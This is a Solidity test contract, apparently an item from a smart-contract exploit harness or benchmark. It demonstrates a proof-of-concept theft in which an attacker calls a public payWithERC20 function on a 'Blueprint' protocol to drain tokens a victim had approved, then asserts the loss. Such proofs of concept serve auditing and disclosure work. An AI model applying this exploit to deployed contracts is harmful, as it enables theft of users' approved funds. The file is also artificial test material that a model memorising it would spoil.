// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_306_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        // Admin configures payment token and costs (normal protocol setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves Blueprint so protocol can charge fees
        address victim = address(0xBEEF);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Register addresses before any funds move
        _victim(victim);
        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Attacker exploits public payWithERC20 to steal victim's approved tokens
        uint256 stolen = 500e18;
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), stolen, victim, attacker);

        // Assert harmful outcome
        assertEq(mockToken.balanceOf(attacker), stolen, "attacker did not profit");
        assertEq(mockToken.balanceOf(victim), 1000e18 - stolen, "victim did not lose");
    }
}
